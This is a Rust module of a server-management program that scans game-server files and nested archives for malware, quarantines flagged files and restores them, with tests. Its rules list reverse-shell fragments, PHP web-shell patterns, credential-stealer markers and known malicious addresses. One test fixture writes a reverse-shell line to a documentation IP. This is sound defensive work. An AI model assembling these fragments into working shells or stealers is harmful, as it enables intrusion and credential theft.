//! Looks for harmful files. The rules are few and simple, and say plainly what they saw: they find known things and usual
//! tricks, not everything. Nothing is changed. Moving a file away is a request of its own.
use crate::{
    zips,
    few::{Few, cut},
    beneath::{Next, Room, Volume, clean, private_folder},
    config::Limits,
    jobs::{Job, random_id},
    now,
    problem::{Result, problem},
    proxy::save,
    search::patterns,
};
use ring::digest::{Context as Sum, SHA1_FOR_LEGACY_USE_ONLY};
use rustix::fs::{Stat, fstat};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::{
    collections::{BTreeMap, BTreeSet, HashSet},
    io::{BufRead, BufReader, Cursor, Read, Write},
    net::Shutdown,
    os::unix::{fs::OpenOptionsExt, net::UnixStream},
    path::{Path, PathBuf},
    sync::{Mutex, PoisonError},
    time::Duration,
};

/// What a rule wants to see: one of each group.
struct Rule {
    name: &'static str,
    /// Known by its own marks, not only by a habit that honest files can have, too.
    sure: bool,
    groups: &'static [&'static [&'static str]],
}

// The extension Scanner proves with every one of these words that this program sees (its php/Proof.php). Whoever changes them, or gives the program
// the version named there as KNOWN_BEFORE, compares both lists.
const RULES: &[Rule] = &[
    // The harmless file every scanner reports, so that people can try it out.
    Rule { name: "test", sure: true, groups: &[&["EICAR-STANDARD-ANTIVIRUS-TEST-FILE"]] },
    // Programs that mine coins speak this protocol, and nothing on a game server does.
    Rule { name: "miner", sure: false, groups: &[&["stratum+tcp://", "stratum+ssl://", "stratum1+tcp://", "stratum2+tcp://"]] },
    Rule { name: "miner", sure: false, groups: &[&["xmrig", "XMRig"], &["donate-level", "randomx", "RandomX", "cryptonight"]] },
    // The addresses and names of two families that spread through plugins and mods in 2023.
    Rule { name: "known", sure: true, groups: &[&["85.217.144.130", "files-8ie.pages.dev", "dev/neko/nekoclient", "files.skyrage.de", "connect.skyrage.de"]] },
    // Opens a shell for somebody far away.
    Rule { name: "shell", sure: false, groups: &[&["bash -i >& /dev/tcp/", "sh -i >& /dev/tcp/", "nc -e /bin/", "ncat -e /bin/", "bash -i 5<> /dev/tcp/"]] },
    Rule { name: "shell", sure: false, groups: &[&["/dev/tcp/"], &["exec 5<>", "0>&1", "<&5"]] },
    Rule { name: "shell", sure: false, groups: &[&["pty.spawn("], &["socket.socket("], &["os.dup2("]] },
    // Web pages that run what a visitor sends.
    Rule { name: "web_shell", sure: false, groups: &[&["<?php", "<?="], &["eval(base64_decode(", "eval(gzinflate(", "eval(str_rot13(", "assert($_POST", "assert($_REQUEST", "eval($_POST", "eval($_GET", "eval($_REQUEST", "system($_GET", "system($_POST", "system($_REQUEST", "passthru($_", "shell_exec($_"]] },
    // Reads the sign-ins of browsers and chat programs and sends them to a webhook.
    Rule { name: "stealer", sure: false, groups: &[&["discord.com/api/webhooks/", "discordapp.com/api/webhooks/"], &["Local Storage/leveldb", "Local Storage\\leveldb", "\\Local Storage\\", "Login Data"]] },
];

const MOST_FOUND: usize = 1000;
/// Of a name in an archive. There may be 65000 signs, and archives in archives.
const LONGEST_NAME: usize = 500;
/// All files of one archive together.
const ARCHIVE: u64 = 256 * 1024 * 1024;
/// In one archive, and the bytes of the list of them.
const MOST_INSIDE: u64 = 100_000;
const LIST_INSIDE: u64 = 8 * 1024 * 1024;

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Order {
    #[serde(default)]
    folder: String,
    /// Paths that were looked at before and are fine, like in a .gitignore.
    #[serde(default)]
    except: Vec<String>,
    #[serde(default)]
    hidden: Vec<String>,
    /// Comes back with the proof, so that it cannot be an old one: 16 to 64 letters and digits.
    #[serde(default)]
    prove: Option<String>,
}

#[derive(Debug, Serialize)]
struct Hit {
    path: String,
    /// The file in the archive.
    inside: Option<String>,
    rule: String,
    sure: bool,
    by: &'static str,
}

struct Matcher {
    words: aho_corasick::AhoCorasick,
    all: Vec<&'static str>,
}

impl Matcher {
    fn new() -> Result<Self> {
        let all: Vec<&'static str> = RULES.iter().flat_map(|rule| rule.groups.iter().flat_map(|group| group.iter().copied())).collect::<HashSet<_>>().into_iter().collect();
        Ok(Self { words: aho_corasick::AhoCorasick::new(&all).map_err(|error| problem("inside", error.to_string()))?, all })
    }

    fn seen(&self, bytes: &[u8]) -> HashSet<&'static str> {
        self.words.find_overlapping_iter(bytes).map(|found| self.all[found.pattern().as_usize()]).collect()
    }

    fn look(&self, bytes: &[u8]) -> Vec<&'static Rule> {
        let seen = self.seen(bytes);
        let mut names = HashSet::new();
        let fits = |rule: &&Rule| rule.groups.iter().all(|group| group.iter().any(|word| seen.contains(word)));
        if seen.is_empty() { vec![] } else { RULES.iter().filter(fits).filter(|rule| names.insert(rule.name)).collect() }
    }
}

/// ClamAV, when the owner has it running: the file goes to it over its own socket.
struct Clam(PathBuf);

impl Clam {
    fn there(socket: &Path) -> Option<Self> {
        let clam = Self(socket.to_owned());
        clam.ask(b"zPING\0", &[]).ok().filter(|answer| answer == "PONG").map(|_| clam)
    }

    fn ask(&self, command: &[u8], bytes: &[u8]) -> std::io::Result<String> {
        let mut stream = UnixStream::connect(&self.0)?;
        stream.set_read_timeout(Some(Duration::from_secs(60)))?;
        stream.set_write_timeout(Some(Duration::from_secs(20)))?;
        stream.write_all(command)?;
        if !bytes.is_empty() {
            for piece in bytes.chunks(256 * 1024) {
                stream.write_all(&(piece.len() as u32).to_be_bytes())?;
                stream.write_all(piece)?;
            }
            stream.write_all(&[0; 4])?;
        }
        stream.shutdown(Shutdown::Write)?;
        let mut answer = String::new();
        stream.take(1000).read_to_string(&mut answer)?;
        Ok(answer.trim_end_matches(['\0', '\n']).to_owned())
    }

    /// The name of what it found.
    fn look(&self, bytes: &[u8]) -> Option<String> {
        let answer = self.ask(b"zINSTREAM\0", bytes).ok()?;
        answer.strip_prefix("stream: ")?.strip_suffix(" FOUND").map(str::to_owned)
    }
}

/// One look at a file as it is, or at an archive file by file.
struct Look<'a> {
    job: &'a Job,
    matcher: &'a Matcher,
    /// Hears in which file of the archive which rule saw something. False: that was enough.
    hit: &'a mut dyn FnMut(Option<&str>, &'static Rule) -> bool,
    /// Bytes that may still come out of the archive.
    left: u64,
    /// Bytes that may still be in memory at the same time, for archives in archives.
    room: u64,
    /// Everything was seen.
    whole: bool,
    enough: bool,
}

/// False: not everything in it could be looked at.
fn look(job: &Job, matcher: &Matcher, bytes: &[u8], most: u64, hit: &mut dyn FnMut(Option<&str>, &'static Rule) -> bool) -> bool {
    let mut look = Look { job, matcher, hit, left: ARCHIVE, room: most.saturating_mul(2), whole: true, enough: false };
    if !look.archive(bytes, "", 0) {
        look.rules(bytes, None);
    }
    look.whole
}

impl Look<'_> {
    fn rules(&mut self, bytes: &[u8], name: Option<&str>) {
        for rule in self.matcher.look(bytes) {
            self.enough = self.enough || !(self.hit)(name, rule);
        }
    }

    /// Plugins and mods are zip files, and hold others. Three deep is enough for all honest ones. False: this is no archive.
    fn archive(&mut self, bytes: &[u8], above: &str, deep: u8) -> bool {
        if !bytes.starts_with(b"PK\x03\x04") {
            return false;
        }
        let archive = if deep > 2 { None } else { zips::open(Cursor::new(bytes), MOST_INSIDE.min(self.room / 512), LIST_INSIDE.min(self.room / 4)).ok() };
        let Some(mut archive) = archive else {
            self.whole = false;
            return false;
        };
        for at in 0..archive.len() {
            if self.enough || self.job.go_on().is_err() {
                break;
            }
            let Ok(entry) = archive.by_index(at) else {
                self.whole = false;
                continue;
            };
            if entry.is_dir() {
                continue;
            }
            let name = entry.name().unwrap_or_default();
            let name = format!("{above}{}{}", cut(&name, LONGEST_NAME), if name.len() > LONGEST_NAME { "\u{2026}" } else { "" });
            // A buffer that grows may be twice as big as what is in it.
            let most = self.left.min(self.room / 2);
            let mut inside = Vec::new();
            let read = entry.take(most + 1).read_to_end(&mut inside);
            let held = inside.capacity() as u64;
            self.whole &= read.is_ok() && inside.len() as u64 <= most;
            self.left = self.left.saturating_sub(inside.len() as u64);
            self.room = self.room.saturating_sub(held);
            if !self.archive(&inside, &format!("{name}!"), deep + 1) {
                self.rules(&inside, Some(&name));
            }
            self.room = self.room.saturating_add(held);
            if self.left == 0 {
                self.whole = false;
                break;
            }
        }
        true
    }
}

/// "Nothing found" is only worth something from a scan that can find. So each one first gets something to find, in memory:
/// for every word of every rule a piece that has it, one by one and all together in an archive.
fn prove(job: &Job, matcher: &Matcher, rules: &'static [Rule], word: &str) -> Result<Value> {
    let blind = |what: &str| problem("blind", format!("The scan did not see its own test ({what}). Restart the program: systemctl restart byteprint-node."));
    let mut pieces = Vec::new();
    for rule in rules {
        for (at, group) in rule.groups.iter().enumerate() {
            for one in *group {
                // With the first word of each other group, because a rule wants to see one of each.
                let words = rule.groups.iter().enumerate().map(|(other, group)| if other == at { *one } else { group[0] });
                pieces.push((format!("{}/{}", rule.name, pieces.len()), rule.name, *one, format!("{word}\n{}\n{word}", words.collect::<Vec<_>>().join("\n"))));
            }
        }
    }
    let mut archive = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let packed = |error: zip::result::ZipError| problem("inside", error.to_string());
    let mut seen = BTreeMap::from_iter(rules.iter().map(|rule| (rule.name, true)));
    for (name, rule, one, text) in &pieces {
        let mut found = false;
        look(job, matcher, text.as_bytes(), LIST_INSIDE, &mut |_, by| {
            found |= by.name == *rule;
            true
        });
        // Some words hold another one of their rule, so each is asked for by itself, too.
        if !found || !matcher.seen(text.as_bytes()).contains(one) {
            seen.insert(rule, false);
        }
        archive.start_file(name.as_str(), zip::write::SimpleFileOptions::default()).map_err(packed)?;
        archive.write_all(text.as_bytes())?;
    }
    let mut inside = HashSet::new();
    look(job, matcher, &archive.finish().map_err(packed)?.into_inner(), LIST_INSIDE, &mut |name, by| {
        inside.insert((name.unwrap_or_default().to_owned(), by.name));
        true
    });
    // Somebody who stops the job ends the test in the middle, and that is no blindness.
    job.go_on()?;
    if let Some((rule, _)) = seen.iter().find(|(_, seen)| !**seen) {
        return Err(blind(rule));
    }
    if !pieces.iter().all(|(name, rule, ..)| inside.contains(&(name.clone(), *rule))) {
        return Err(blind("archive"));
    }
    Ok(json!({ "word": word, "rules": seen, "archive": true }))
}

pub fn scan(job: &Job, volume: &Volume, order: &Order, limits: &Limits, clamd: &Path) -> Result<Value> {
    if order.prove.as_ref().is_some_and(|word| !(16..=64).contains(&word.len()) || !word.bytes().all(|byte| byte.is_ascii_alphanumeric())) {
        return Err(problem("question", "The word for the proof has 16 to 64 letters and digits."));
    }
    let word = order.prove.clone().unwrap_or_else(random_id);
    let (matcher, clam) = (Matcher::new()?, Clam::there(clamd));
    prove(job, &matcher, RULES, &word)?;
    let (hidden, except) = (patterns(&order.hidden)?, patterns(&order.except)?);
    let most = limits.read_mb * 1024 * 1024;
    let (mut hits, mut left_out, mut looked, mut partly) = (Few::<Hit>::new(MOST_FOUND), 0u64, 0u64, 0u64);
    let mut end = Ok(());
    job.step("scanning");
    let seen = volume.walk(&clean(&order.folder)?, &mut |found| {
        end = job.go_on();
        if end.is_err() || hits.is_full() {
            return Next::Stop;
        }
        if except.matched(found.path, found.is_folder()).is_ignore() {
            return Next::Skip;
        }
        if !found.is_file() || found.size() == 0 {
            return Next::Go;
        }
        // Names the egg hides are not told, but that something is there is.
        let path = if hidden.matched_path_or_any_parents(found.path, false).is_ignore() { "?".to_owned() } else { found.path.to_owned() };
        job.tell(|state| {
            state.files += 1;
            state.now.clone_from(&path);
        });
        let mut bytes = Vec::new();
        let read = found.size() <= most && found.open().is_ok_and(|file| file.take(most + 1).read_to_end(&mut bytes).is_ok());
        if !read || bytes.len() as u64 > most {
            left_out += 1;
            return Next::Go;
        }
        looked += 1;
        job.tell(|state| state.done += bytes.len() as u64);
        let mut hit = |inside: Option<&str>, rule: &str, sure: bool, by: &'static str| {
            let size = path.len() + inside.map_or(0, str::len) + rule.len();
            hits.add(Hit { path: path.clone(), inside: inside.map(str::to_owned), rule: rule.to_owned(), sure, by }, size);
            !hits.is_full()
        };
        if !look(job, &matcher, &bytes, most, &mut |inside, rule| hit(inside, rule.name, rule.sure, "rules")) {
            partly += 1;
        }
        if let Some(name) = clam.as_ref().and_then(|clam| clam.look(&bytes)) {
            hit(None, &name, true, "clamav");
        }
        Next::Go
    })?;
    end?;
    // It could still see at the end, too, and with the program it was started from.
    let proof = prove(job, &matcher, RULES, &word)?;
    if crate::own::exchanged() {
        return Err(problem("exchanged", "The file of this program was written over during the scan. Restart it: systemctl restart byteprint-node."));
    }
    // What was looked at only in part counts among what was left out, so that nobody reads "all is well" there.
    Ok(json!({ "proof": proof, "found": hits.items, "files": looked, "left_out": left_out + partly + seen.unread, "partly": partly, "early": hits.is_full(), "clamav": clam.is_some() }))
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Paths {
    paths: Vec<String>,
    /// What the panel saw when somebody decided. A file that is another one by now stays where it is.
    #[serde(default)]
    expect: BTreeMap<String, Expect>,
}

#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Expect {
    sha1: Option<String>,
    size: Option<u64>,
    modified: Option<i64>,
}

impl Expect {
    fn is(&self, sha1: &str, about: &Stat) -> bool {
        self.sha1.as_ref().is_none_or(|sum| sum.eq_ignore_ascii_case(sha1)) && self.size.is_none_or(|size| i64::try_from(size) == Ok(about.st_size)) && self.modified.is_none_or(|time| time == about.st_mtime)
    }
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Back {
    id: String,
    disk: u64,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Id {
    id: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct Note {
    id: String,
    path: String,
    size: u64,
    executable: bool,
    modified: i64,
    moved: u64,
    /// Of the bytes that lie here. Missing in notes from before 1.1.0.
    #[serde(default)]
    sha1: Option<String>,
}

/// Copies a file and makes the sum of the very bytes that arrive.
fn copy(job: &Job, from: impl Read, place: &Path) -> std::io::Result<(u64, String)> {
    let mut to = std::fs::File::options().write(true).create_new(true).mode(0o600).open(place)?;
    let (mut sum, mut size) = (Sum::new(&SHA1_FOR_LEGACY_USE_ONLY), 0);
    let mut from = BufReader::with_capacity(128 * 1024, from);
    loop {
        job.go_on()?;
        let bytes = from.fill_buf()?;
        let count = bytes.len();
        if count == 0 {
            return Ok((size, sum.finish().as_ref().iter().map(|byte| format!("{byte:02x}")).collect()));
        }
        sum.update(bytes);
        to.write_all(bytes)?;
        size += count as u64;
        from.consume(count);
    }
}

/// Where files of one server lie that were moved away: out of its reach, never run, and only as bytes.
pub struct Away(PathBuf);

impl Away {
    pub fn of(state: &Path, server: &str) -> Self {
        Self(state.join("away").join(server))
    }

    pub fn put(&self, job: &Job, volume: &Volume, wanted: &Paths, limits: &Limits) -> Result<Value> {
        if wanted.paths.is_empty() || wanted.paths.len() > 100 {
            return Err(problem("question", "Name 1 to 100 files."));
        }
        let expect = wanted.expect.iter().map(|(path, expect)| Ok((clean(path)?, expect))).collect::<Result<BTreeMap<_, _>>>()?;
        private_folder(&self.0)?;
        let _alone = Alone::here(&self.0)?;
        // They lie on the disk of `state`, which may be another one than that of the servers.
        let room = Room::measure(&Volume::plain(&self.0)?, 0, limits.keep_free_mb)?;
        let (mut files, mut bytes) = self.notes().iter().fold((0, 0u64), |(files, bytes), note| (files + 1, bytes + note.size));
        let mut moved = Vec::new();
        for path in &wanted.paths {
            let path = clean(path)?;
            let mut from = volume.read(&path)?;
            let about = fstat(&from)?;
            let size = u64::try_from(about.st_size).unwrap_or(0);
            if size > limits.archive_mb * 1024 * 1024 {
                return Err(problem("too_big", "This file is too big to be moved."));
            }
            (files, bytes) = (files + 1, bytes.saturating_add(size));
            if files > MOST_AWAY || bytes > limits.away_mb.saturating_mul(1024 * 1024) {
                return Err(problem("away_full", "So many files of this server were moved away that no more fit. Delete some of them for good first."));
            }
            room.take_disk(size)?;
            let mut note = Note { id: random_id(), path, size, executable: about.st_mode & 0o100 != 0, modified: about.st_mtime, moved: now(), sha1: None };
            let place = self.0.join(&note.id);
            let expect = expect.get(&note.path);
            let end = copy(job, Read::by_ref(&mut from).take(size), &place).map_err(Into::into).and_then(|(copied, sha1)| {
                let changed = || problem("changed", "This file is not the one any more that was looked at.");
                if expect.is_some_and(|expect| copied != size || !expect.is(&sha1, &about)) {
                    return Err(changed());
                }
                note.sha1 = Some(sha1);
                save(&place.with_extension("json"), &note)?;
                // The name may lead to another file by now, or somebody wrote into this one. What was not copied must not go.
                let (after, there) = (fstat(&from)?, volume.stat(&note.path)?);
                let same = (there.st_dev, there.st_ino) == (about.st_dev, about.st_ino);
                let quiet = (after.st_size, after.st_mtime, after.st_mtime_nsec) == (about.st_size, about.st_mtime, about.st_mtime_nsec);
                if !same || (expect.is_some() && !quiet) {
                    return Err(changed());
                }
                volume.remove_file(&note.path)
            });
            if let Err(problem) = end {
                let _ = (std::fs::remove_file(&place), std::fs::remove_file(place.with_extension("json")));
                return Err(problem);
            }
            moved.push(note);
        }
        Ok(json!({ "moved": moved }))
    }

    fn notes(&self) -> Vec<Note> {
        let notes = std::fs::read_dir(&self.0).into_iter().flatten().flatten().filter(|entry| entry.path().extension().is_some_and(|end| end == "json"));
        notes.filter_map(|entry| serde_json::from_slice(&std::fs::read(entry.path()).ok()?).ok()).collect()
    }

    pub fn list(&self) -> Value {
        let mut notes = self.notes();
        notes.sort_by_key(|note| std::cmp::Reverse(note.moved));
        json!({ "away": notes })
    }

    fn find(&self, id: &str) -> Result<(PathBuf, Note)> {
        let missing = || problem("not_found", "There is no such file any more.");
        if id.len() != 32 || !id.bytes().all(|b| b.is_ascii_alphanumeric()) {
            return Err(missing());
        }
        let place = self.0.join(id);
        let note = std::fs::read(place.with_extension("json")).ok().and_then(|text| serde_json::from_slice(&text).ok());
        Ok((place, note.ok_or_else(missing)?))
    }

    pub fn back(&self, volume: &Volume, wanted: &Back, limits: &Limits) -> Result<Value> {
        let (place, note) = self.find(&wanted.id)?;
        if volume.stat(&note.path).is_ok() {
            return Err(problem("exists", "This name is taken."));
        }
        let room = Room::measure(volume, wanted.disk, limits.keep_free_mb)?;
        let mut file = volume.write(&note.path, &room, None)?;
        std::io::copy(&mut std::fs::File::open(&place)?, &mut file)?;
        file.done(Some(note.modified), note.executable)?;
        self.delete(&note.id)?;
        Ok(json!({ "path": note.path }))
    }

    pub fn delete(&self, id: &str) -> Result<Value> {
        let (place, _) = self.find(id)?;
        std::fs::remove_file(&place)?;
        std::fs::remove_file(place.with_extension("json"))?;
        Ok(json!({}))
    }
}

/// Files one server may have here.
const MOST_AWAY: usize = 1000;

/// Two requests at the same moment would each count without the other.
struct Alone(PathBuf);

static BUSY: Mutex<BTreeSet<PathBuf>> = Mutex::new(BTreeSet::new());

impl Alone {
    fn here(folder: &Path) -> Result<Self> {
        let mut busy = BUSY.lock().unwrap_or_else(PoisonError::into_inner);
        if busy.insert(folder.to_owned()) { Ok(Self(folder.to_owned())) } else { Err(problem("busy", "Files of this server are being moved right now.")) }
    }
}

impl Drop for Alone {
    fn drop(&mut self) {
        BUSY.lock().unwrap_or_else(PoisonError::into_inner).remove(&self.0);
    }
}

fn everything_away(state: &Path) -> impl Iterator<Item = Away> {
    std::fs::read_dir(state.join("away")).into_iter().flatten().flatten().map(|entry| Away(entry.path()))
}

/// How much was moved away on this machine, and how much of it lies there for longer than the owner wants.
pub fn about_away(state: &Path, days: u64) -> Value {
    let (mut all, mut old) = ((0u64, 0u64), (0u64, 0u64));
    for note in everything_away(state).flat_map(|away| away.notes()) {
        all = (all.0 + 1, all.1 + note.size);
        if is_old(&note, days) {
            old = (old.0 + 1, old.1 + note.size);
        }
    }
    json!({ "files": all.0, "bytes": all.1, "old_files": old.0, "old_bytes": old.1, "days": days })
}

fn is_old(note: &Note, days: u64) -> bool {
    note.moved + days * 24 * 3600 < now()
}

/// Deletes for good what was moved away longer ago than the owner's `away_days`. Only when an administrator says so.
pub fn clear(state: &Path, days: u64) -> Value {
    let (mut files, mut bytes) = (0u64, 0u64);
    for away in everything_away(state) {
        for note in away.notes().iter().filter(|note| is_old(note, days)) {
            if away.delete(&note.id).is_ok() {
                (files, bytes) = (files + 1, bytes + note.size);
            }
        }
    }
    json!({ "files": files, "bytes": bytes })
}

/// `scan/delete` as a question.
pub fn delete(away: &Away, wanted: &Id) -> Result<Value> {
    away.delete(&wanted.id)
}

/// Files of servers that are gone from this node.
pub fn tidy(state: &Path, volumes: &Path) {
    for entry in std::fs::read_dir(state.join("away")).into_iter().flatten().flatten() {
        if !volumes.join(entry.file_name()).exists() {
            let _ = std::fs::remove_dir_all(entry.path());
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::MetadataExt;

    const SERVER: &str = "438a9b95-a9b8-44fb-ae8b-c85800a4b0d0";

    #[test]
    fn not_without_end() {
        let base = tempfile::tempdir().unwrap();
        let state = base.path().join("state");
        std::fs::create_dir_all(base.path().join("volumes").join(SERVER)).unwrap();
        let volume = Volume::open(&base.path().join("volumes"), SERVER).unwrap();
        let limits = Limits { away_mb: 1, keep_free_mb: 0, ..Limits::default() };
        let away = Away::of(&state, SERVER);
        let put = |name: &str| {
            std::fs::write(base.path().join("volumes").join(SERVER).join(name), vec![0; 600 * 1024]).unwrap();
            away.put(&Job::for_tests(), &volume, &Paths { paths: vec![name.into()], expect: BTreeMap::new() }, &limits)
        };
        let id = put("a").unwrap()["moved"][0]["id"].as_str().unwrap().to_owned();
        assert_eq!(put("b").unwrap_err().code, "away_full");
        assert!(volume.stat("b").is_ok(), "it stays where it was");
        // After the time of the owner: told, and deleted when somebody says so.
        assert_eq!(clear(&state, 30)["files"], 0);
        let (place, mut note) = away.find(&id).unwrap();
        note.moved -= 31 * 24 * 3600;
        save(&place.with_extension("json"), &note).unwrap();
        let about = about_away(&state, 30);
        assert_eq!((&about["files"], &about["old_files"], &about["old_bytes"]), (&json!(1), &json!(1), &json!(600 * 1024)));
        assert_eq!(clear(&state, 30), json!({ "files": 1, "bytes": 600 * 1024 }));
        assert_eq!(put("b").unwrap()["moved"].as_array().unwrap().len(), 1);
        let _alone = Alone::here(&away.0).unwrap();
        assert_eq!(put("c").unwrap_err().code, "busy");
    }

    #[test]
    fn a_blind_scan_does_not_say_all_is_well() {
        let job = Job::for_tests();
        let proof = prove(&job, &Matcher::new().unwrap(), RULES, "abcdefghijklmnop").unwrap();
        assert_eq!((&proof["word"], &proof["archive"]), (&json!("abcdefghijklmnop"), &json!(true)));
        assert!(proof["rules"].as_object().unwrap().values().all(|seen| seen == true) && proof["rules"]["miner"] == true);
        // The program lost one single word: the words it looks for are no longer the ones of the rules.
        for lost in RULES.iter().flat_map(|rule| rule.groups.iter().flat_map(|group| group.iter())) {
            let mut matcher = Matcher::new().unwrap();
            let words: Vec<String> = matcher.all.iter().map(|word| if word == lost { "\u{1}lost\u{1}".to_owned() } else { (*word).to_owned() }).collect();
            matcher.words = aho_corasick::AhoCorasick::new(&words).unwrap();
            assert_eq!(prove(&job, &matcher, RULES, "abcdefghijklmnop").unwrap_err().code, "blind", "{lost}");
        }
    }

    #[test]
    fn a_result_has_an_end() {
        let base = tempfile::tempdir().unwrap();
        let files = base.path().join("volumes").join(SERVER);
        std::fs::create_dir_all(&files).unwrap();
        let volume = Volume::plain(&files).unwrap();
        let scan = || scan(&Job::for_tests(), &volume, &serde_json::from_value(json!({})).unwrap(), &Limits::default(), Path::new("/nowhere")).unwrap();
        let pack = |names: &mut dyn Iterator<Item = String>, bytes: &[u8]| {
            let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
            for name in names {
                zip.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
                zip.write_all(bytes).unwrap();
            }
            zip.finish().unwrap().into_inner()
        };
        // Many finds in one archive, each with names of 65000 signs above it.
        let inner = pack(&mut (0..3000).map(|n| format!("{n}")), &test_file());
        let long = "a".repeat(65_000);
        let outer = pack(&mut [format!("b{long}")].into_iter(), &pack(&mut [format!("c{long}")].into_iter(), &inner));
        std::fs::write(files.join("a.jar"), outer).unwrap();
        let end = scan();
        assert_eq!((end["found"].as_array().unwrap().len(), &end["early"]), (MOST_FOUND, &json!(true)));
        assert!(end.to_string().len() < 3 * 1024 * 1024 && end["found"][0]["inside"].as_str().unwrap().contains("\u{2026}!"));

        // What cannot be looked at as a whole is never "all is well": an archive too deep, a list of files without end, a broken one.
        for (name, bytes) in [("deep", pack(&mut ["a".to_owned()].into_iter(), &pack(&mut ["b".to_owned()].into_iter(), &pack(&mut ["c".to_owned()].into_iter(), &pack(&mut ["d".to_owned()].into_iter(), b"x"))))), ("long", pack(&mut (0..200).map(|n| format!("{n}{long}")), b"x")), ("broken", b"PK\x03\x04 nothing".to_vec())] {
            std::fs::write(files.join("a.jar"), bytes).unwrap();
            let end = scan();
            assert_eq!((&end["partly"], &end["left_out"], &end["files"]), (&json!(1), &json!(1), &json!(1)), "{name}");
        }
        std::fs::write(files.join("a.jar"), inner).unwrap();
        assert_eq!(scan()["partly"], 0);
    }

    /// Written in two parts, so that no scanner reports this file.
    fn test_file() -> Vec<u8> {
        [r"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS", "-TEST-FILE!$H+H*"].concat().into_bytes()
    }

    fn zipped(name: &str, bytes: &[u8]) -> Vec<u8> {
        let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
        zip.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
        zip.write_all(bytes).unwrap();
        zip.finish().unwrap().into_inner()
    }

    #[test]
    fn only_the_file_that_was_looked_at() {
        const HI: &str = "c22b5f9178342609428d6f51b2c5af4c0bde6a42"; // of "hi"
        let base = tempfile::tempdir().unwrap();
        let files = base.path().join("volumes").join(SERVER);
        std::fs::create_dir_all(&files).unwrap();
        let (volume, limits, away) = (Volume::plain(&files).unwrap(), Limits::default(), Away::of(base.path(), SERVER));
        let file = files.join("a");
        let put = |expect: Value| away.put(&Job::for_tests(), &volume, &serde_json::from_value(json!({ "paths": ["a"], "expect": { "/a": expect } })).unwrap(), &limits);
        std::fs::write(&file, "hi").unwrap();
        let time = std::fs::metadata(&file).unwrap().mtime();
        for other in [json!({ "sha1": "0".repeat(40) }), json!({ "size": 3 }), json!({ "modified": time - 1 }), json!({ "sha1": HI, "size": 2, "modified": 1 })] {
            assert_eq!(put(other).unwrap_err().code, "changed");
            assert_eq!(std::fs::read(&file).unwrap(), b"hi");
            // Neither the copy nor a note stays.
            assert_eq!(std::fs::read_dir(&away.0).unwrap().count(), 0);
        }
        assert_eq!(put(json!({ "sha1": HI.to_uppercase(), "size": 2, "modified": time })).unwrap()["moved"][0]["sha1"], HI);
        assert!(!file.exists());
        assert_eq!(away.list()["away"][0]["sha1"], HI);
    }

    #[test]
    fn finds_and_moves_away_and_back() {
        let base = tempfile::tempdir().unwrap();
        let files = base.path().join("volumes").join(SERVER);
        std::fs::create_dir_all(files.join("plugins")).unwrap();
        std::fs::write(files.join("plugins/fine.txt"), "discord.com/api/webhooks/ is how our bot posts").unwrap();
        std::fs::write(files.join("bad.txt"), test_file()).unwrap();
        std::fs::write(files.join("start.sh"), "exec 5<>/dev/tcp/203.0.113.1/9001; cat <&5").unwrap();
        std::fs::write(files.join("plugins/a.jar"), zipped("lib/b.jar", &zipped("x.class", b"..http://85.217.144.130:8080/dl.."))).unwrap();
        std::os::unix::fs::symlink("/etc/passwd", files.join("way")).unwrap();
        let volume = Volume::open(&base.path().join("volumes"), SERVER).unwrap();
        let order: Order = serde_json::from_value(json!({})).unwrap();
        let limits = Limits { keep_free_mb: 0, ..Limits::default() };
        let end = scan(&Job::for_tests(), &volume, &order, &limits, Path::new("/nowhere")).unwrap();
        let mut found: Vec<(String, String, String)> = end["found"].as_array().unwrap().iter().map(|hit| (hit["path"].as_str().unwrap().into(), hit["inside"].as_str().unwrap_or("").into(), hit["rule"].as_str().unwrap().into())).collect();
        found.sort();
        let want = [("bad.txt", "", "test"), ("plugins/a.jar", "lib/b.jar!x.class", "known"), ("start.sh", "", "shell")];
        assert_eq!(found, want.map(|(a, b, c)| (a.to_owned(), b.to_owned(), c.to_owned())));

        let away = Away::of(base.path(), SERVER);
        assert_eq!(away.put(&Job::for_tests(), &volume, &Paths { paths: vec!["way".into()], expect: BTreeMap::new() }, &limits).unwrap_err().code, "link");
        let id = away.put(&Job::for_tests(), &volume, &Paths { paths: vec!["/bad.txt".into()], expect: BTreeMap::new() }, &limits).unwrap()["moved"][0]["id"].as_str().unwrap().to_owned();
        assert!(!files.join("bad.txt").exists());
        assert_eq!(away.list()["away"][0]["path"], "bad.txt");
        assert_eq!(away.find("../../secret").unwrap_err().code, "not_found");
        std::fs::write(files.join("bad.txt"), "new").unwrap();
        assert_eq!(away.back(&volume, &Back { id: id.clone(), disk: 0 }, &limits).unwrap_err().code, "exists");
        std::fs::remove_file(files.join("bad.txt")).unwrap();
        away.back(&volume, &Back { id, disk: 0 }, &limits).unwrap();
        assert_eq!(std::fs::read(files.join("bad.txt")).unwrap(), test_file());
        assert_eq!(away.list()["away"].as_array().unwrap().len(), 0);
    }
}
